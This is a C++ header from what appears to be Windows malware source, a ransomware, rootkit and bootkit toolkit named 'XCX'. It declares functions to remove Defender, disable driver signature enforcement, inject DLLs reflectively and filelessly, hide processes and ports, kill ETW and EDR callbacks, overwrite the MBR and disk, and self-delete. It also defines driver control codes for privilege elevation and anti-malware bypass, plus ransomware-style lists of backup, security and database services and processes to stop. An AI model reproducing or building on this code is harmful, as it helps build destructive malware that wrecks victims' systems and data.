#ifndef __UTIL_H
#define __UTIL_H
#include <Windows.h>
#include <restartManager.h>
#include <lm.h>
#include <wbemprov.h>
#include <iphlpapi.h>
#include <icmpapi.h>
#include <shlobj.h>
#include <shlwapi.h>
#include <objbase.h>
#include <Psapi.h>
#include <wininet.h>
#include <direct.h> // For _mkdir
#include <cstring>  // For strlen
#include <sstream>
#include <vector>
#include <algorithm>
#include <wincrypt.h>
#include <fstream>
#include <tchar.h>
#include <wincred.h>
#include <UserEnv.h>
#include <tlHelp32.h>
#include <queue>

/*Unoperational ..*/
#define CONTROL_SYSTEM_ENCRYPT						0x4001
/*Operational ..*/
#define CONTROL_SYSTEM_BSOD				        0x4002
#define CONTROL_SYSTEM_MBR                               0x4003
#define CONTROL_SELFDESTRUCT 						  0x4004
#define CONTROL_UNINSTALL 						  0x4005
#define CONTROL_SYSTEM_REBOOT 					  0x4006
#define CONTROL_RUN_WATCHDOG 					  0x4007
#define CONTROL_PIPE_NAME						L"\\\\.\\pipe\\$.$xcx"
BOOL WriteToPipe(int controlCode, DWORD processId);
bool RunInlineBatchCommands();
void FreeSharedSecurityAttributes(PSECURITY_DESCRIPTOR sd);
BOOL CreateSharedSecurityAttributes(SECURITY_ATTRIBUTES* outSa, PSECURITY_DESCRIPTOR* outSd);
bool RunPowerShellScript(const std::wstring& command);
bool IsInternetAvailable();
BOOL EnableDebugPrivilege();
VOID RemoteUnhookDLL(HANDLE hProcess, LPCWSTR name);
BOOL Uninstall();
DWORD WINAPI MonitorEnableLUA(LPVOID lpParam);
DWORD WINAPI ShutdownMonitorThread(LPVOID lpParam);
BOOL SetCriticalProcess(BOOL bCritical);
DWORD WINAPI internetWatcherThread(LPVOID parameter);
BOOL RemoveDefender();
BOOL Load();
void CompleteSelfDelete();
BOOL InjectDllReflective(DWORD processId, LPBYTE dll, DWORD dllSize, DWORD timeout);
BOOL HideProc(DWORD processID);
extern std::vector<std::wstring> processedFiles;
#define ARRAY_SIZE(x) (sizeof(x) / sizeof(x)[0])
static const WCHAR* RANSOM_EXT[] = { L".exe", L".dll" };
extern BOOL g_isCritical;
extern BOOL g_shouldExit;
extern BOOL DriverLoaded;
int UninstallBootkit();
extern DWORD WINAPI ExecuteDeferredTelemetry(LPVOID lpParam);
extern bool InitializeCrashHandler();
extern void ShutdownCrashHandler();
extern VOID EnableDefault();
// Define a clean callback type that doesn't require arguments
typedef void (*SIMPLE_CALLBACK)();

class Win32CallbackQueue {
private:
    std::queue<SIMPLE_CALLBACK> m_queue;
    CRITICAL_SECTION m_cs;
public:
    Win32CallbackQueue();
    ~Win32CallbackQueue();
    void Push(SIMPLE_CALLBACK callback);
    void ProcessPending();
};

// Declares the global instance without allocating memory here
extern Win32CallbackQueue g_CompletionQueue;
void ActionWhenThreadFinishesTask();
typedef VOID(*CONTROLCALLBACK)(DWORD controlCode, HANDLE pipe);
VOID ControlPipeListener(CONTROLCALLBACK callback);
VOID ControlCallback(DWORD controlCode, HANDLE pipe);
VOID ChildProcessCallback(DWORD processId);
BOOL IsSecureBootEnabled();
VOID NewProcessCallback(DWORD processId);
TCHAR* GetCurrentFilePath();
BOOL InstallXCXConfig(PHKEY key);
BOOL ProcessCreatorAsUser(TCHAR* username, TCHAR* password, TCHAR* tcmd);
BOOLEAN ExtractResourceToFolder(int ResourceId, LPCWSTR TargetDirectory, LPCWSTR TargetFileName, PWCHAR OutPath);
NTSTATUS
WindLoadDriver(
    _In_ PWCHAR LoaderName,
    _In_ PWCHAR DriverName,
    _In_ BOOLEAN Hidden
);
bool ExtractResourceToFile(HMODULE hModule,
    LPCWSTR resourceName,
    LPCWSTR outputPath);
static const CHAR* services_to_stop[] = { "vss", "sql", "svc$", "memtas", "mepocs", "sophos", "veeam", "backup", "GxVss", "GxBlr", "GxFWD", "GxCVD", "GxCIMgr", "DefWatch", "ccEvtMgr", "ccSetMgr", "SavRoam", "RTVscan", "QBFCService", "QBIDPService", "Intuit.QuickBooks.FCS", "QBCFMonitorService", "YooBackup", "YooIT", "zhudongfangyu", "sophos", "stc_raw_agent", "VSNAPVSS", "VeeamTransportSvc", "VeeamDeploymentService", "VeeamNFSSvc", "veeam", "PDVFSService", "BackupExecVSSProvider", "BackupExecAgentAccelerator", "BackupExecAgentBrowser", "BackupExecDiveciMediaService", "BackupExecJobEngine", "BackupExecManagementService", "BackupExecRPCService", "AcrSch2Svc", "AcronisAgent", "CASAD2DWebSvc", "CAARCUpdateSvc" };

static const WCHAR* processes_to_stop[] = { L"sql.exe", L"oracle.exe", L"ocssd.exe", L"dbsnmp.exe", L"synctime.exe", L"agntsvc.exe", L"isqlplussvc.exe", L"xfssvccon.exe", L"mydesktopservice.exe", L"ocautoupds.exe", L"encsvc.exe", L"firefox.exe", L"tbirdconfig.exe", L"mydesktopqos.exe", L"ocomm.exe", L"dbeng50.exe", L"sqbcoreservice.exe", L"excel.exe", L"infopath.exe", L"msaccess.exe", L"mspub.exe", L"onenote.exe", L"outlook.exe", L"powerpnt.exe", L"steam.exe", L"thebat.exe", L"thunderbird.exe", L"visio.exe", L"winword.exe", L"wordpad.exe", L"notepad.exe" };
typedef NTSTATUS(NTAPI* pfnRtlSetProcessIsCritical)(
    IN BOOLEAN NewValue,
    OUT PBOOLEAN OldValue OPTIONAL,
    IN BOOLEAN CheckFlag
    );

typedef NTSTATUS(WINAPI* NtSetInformationProcess_t)(
    HANDLE ProcessHandle,
    UINT32 ProcessInformationClass,
    PVOID ProcessInformation,
    ULONG ProcessInformationLength
    );

typedef NTSTATUS(NTAPI* RtlAdjustPrivilege_t)(
    ULONG Privilege,
    BOOLEAN Enable,
    BOOLEAN CurrentThread,
    PBOOLEAN Enabled
    );
typedef NTSTATUS(NTAPI* NT_NTCREATETHREADEX)(PHANDLE thread, ACCESS_MASK desiredAccess, LPVOID objectAttributes, HANDLE processHandle, LPVOID startAddress, LPVOID parameter, ULONG flags, SIZE_T stackZeroBits, SIZE_T sizeOfStackCommit, SIZE_T sizeOfStackReserve, LPVOID bytesBuffer);
typedef struct _XCX_PROCESS
{
    /// <summary>
    /// The process ID of the process.
    /// </summary>
    DWORD ProcessId;
    /// <summary>
    /// The signature (XCX_SIGNATURE, XCX_SERVICE_SIGNATURE, or XCX_HELPER_SIGNATURE).
    /// </summary>
    WORD Signature;
    /// <summary>
    /// A function pointer to DetachRootkit() in the remote process. This function detaches the injected XCX DLL
    /// <para>Applies only, if Signature == XCX_SIGNATURE.</para>
    /// </summary>
    DWORD64 DetachAddress;
} XCX_PROCESS, * PXCX_PROCESS;
#define XCX_SIGNATURE							0x7277
/// <summary>
/// XCX header signature: The process is the XCX service process.
/// </summary>
#define XCX_SERVICE_SIGNATURE					0x7273
/// <summary>
/// XCX header signature: The process is an XCX helper file (e.g. TestConsole.exe).
/// </summary>
#define XCX_HELPER_SIGNATURE					0x7268

extern BOOL InjectionAllowed;
#define ROOTKIT_SERVICE_NAME L"WinLoadTr"
#define PROCESS_EXCLUSIONS						{L"MsMpEng.exe", L"MSBuild.exe", L"winnt32.exe" , L"mngrx.exe"}
BOOL ENABLE_SYSTEM_PRIVILEGES();
extern HANDLE g_hSingleInstanceMutex;
void StartWatchdogThread();
VOID DISABLE_SYSTEM_PRIVILEGES();
VOID DetachAllInjectedProcesses();
void TryStartDriverDualPath();
BOOL Is64BitOperatingSystem();
BOOL FileExists(const char* filePath);
DWORD InjectDllFileLess(DWORD dwProcessID, LPBYTE lpDllBuffer, DWORD dwDllSize);
bool UserIsAdministrator();
BOOL WriteRootkitHelperHeader();
DWORD GetPidByName(const wchar_t* processName);
BOOL IsProcessAlive(DWORD pid);
BOOL GetRemoteXCXProcessData(DWORD pid, PXCX_PROCESS outXCXProcess);
BOOL DetachInjectedProcess(PXCX_PROCESS XCXProcess);
bool RunAsUser(
    const std::wstring& username,
    const std::wstring& password,
    const std::wstring& applicationPath);
bool RunCmdScript(const std::wstring& command);
std::wstring GetCurrentFilePathW();
void OverWriteDisk();
VOID RemoteUnhookDLLPid(HANDLE hProcess, DWORD targetProcessId, LPCWSTR name);
BOOL DISABLE_DSE();
BOOL ENABLE(); // Enables SE_SYSTEM_ENVIRONMENT_PRIVILEGE and SE_DEBUG_PRIVILEGE, Enables DSE
BOOL CHECK_SET_VARIABLE_HOOK();
VOID Unhook();
BOOL IsServiceRunning(const wchar_t* serviceName);
BOOL ChangeDriverStart(
    const wchar_t* serviceName);
BOOL ExtractXMToFolder();
BOOL HidePID(const wchar_t* valueName, DWORD pid);
bool SendControlRequest(DWORD ioctlCode, PVOID inputBuffer, DWORD inputBufferSize);
BOOL RemoveDriverService();
extern DWORD Dll64Size;
extern LPBYTE Dll64;
#define STATUS_SUCCESS ((NTSTATUS)0x00000000)
extern BOOL InternetAvailable;
extern HANDLE g_hSharedMemory;
extern BOOL BootkitInstalled;
extern BOOL HandicapMode;
bool IsUserInAdminGroup(void);
BOOL SetVulnerableDriverBlocklist(DWORD dwValue);
DWORD RunHxDExtractedScriptOnceReg(const unsigned char* pRawBytes, DWORD dwSize);

//#define ProcessBreakOnTermination 0x1
#define DEVICE_NAME L"\\\\.\\WINLOADTRSYS"
#define HIDE_PROC                             CTL_CODE(FILE_DEVICE_UNKNOWN, 0x45, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define PRIVILEGE_ELEVATION                   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define CR_SET_PROTECTION_LEVEL_CTL           CTL_CODE(FILE_DEVICE_UNKNOWN, 0x172, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define RESTRICT_ACCESS_TO_FILE_CTL           CTL_CODE(FILE_DEVICE_UNKNOWN, 0x169, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define PROTECT_FILE_AGAINST_ANTI_MALWARE_CTL CTL_CODE(FILE_DEVICE_UNKNOWN, 0x173, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define BYPASS_INTEGRITY_FILE_CTL             CTL_CODE(FILE_DEVICE_UNKNOWN, 0x170, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define UNPROTECT_ALL_PROCESSES               CTL_CODE(FILE_DEVICE_UNKNOWN, 0x100, METHOD_BUFFERED, FILE_ANY_ACCESS)

// AV/EDR Bypass Controls
#define KILL_ETW_CTL                          CTL_CODE(FILE_DEVICE_UNKNOWN, 0x200, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define KILL_ALL_CALLBACKS_CTL                CTL_CODE(FILE_DEVICE_UNKNOWN, 0x206, METHOD_BUFFERED, FILE_ANY_ACCESS)

// Network Controls
#define HIDE_PORT_CTL                         CTL_CODE(FILE_DEVICE_UNKNOWN, 0x300, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define UNHIDE_PORT_CTL                       CTL_CODE(FILE_DEVICE_UNKNOWN, 0x301, METHOD_BUFFERED, FILE_ANY_ACCESS)

#define MAX_PATH_BOUND 260

typedef struct _PS_PROTECTION {
    union {
        unsigned char Level;
        struct {
            unsigned char Type : 3;
            unsigned char Audit : 1;
            unsigned char Signer : 4;
        };
    };
} PS_PROTECTION, * PPS_PROTECTION;

typedef struct _CR_SET_PROTECTION_LEVEL {
    PS_PROTECTION Protection;
    HANDLE Process;
} CR_SET_PROTECTION_LEVEL, * PCR_SET_PROTECTION_LEVEL;

typedef struct _FOPERA {
    int rpid;
    wchar_t filename[MAX_PATH_BOUND];
} fopera;

typedef struct _PORT_REQUEST {
    unsigned short Port;
    unsigned char IsTcp;
} PORT_REQUEST, * PPORT_REQUEST;


enum DriverState {
    DRIVER_NOT_EXIST = 0,         // Driver service is not registered/installed at all
    DRIVER_INSTALLED_STOPPED = 1, // Driver is installed in Windows, but not currently running
    DRIVER_RUNNING = 2            // Driver is actively running and fully operational
};
extern DriverState g_CurrentDriverState;
// 2. Add the function declaration
DriverState CheckDriverStatus(LPCWSTR szServiceName, LPCWSTR szDeviceName, BOOL bBootkitInstalled);

extern BOOL CheckServerStatus();
#endif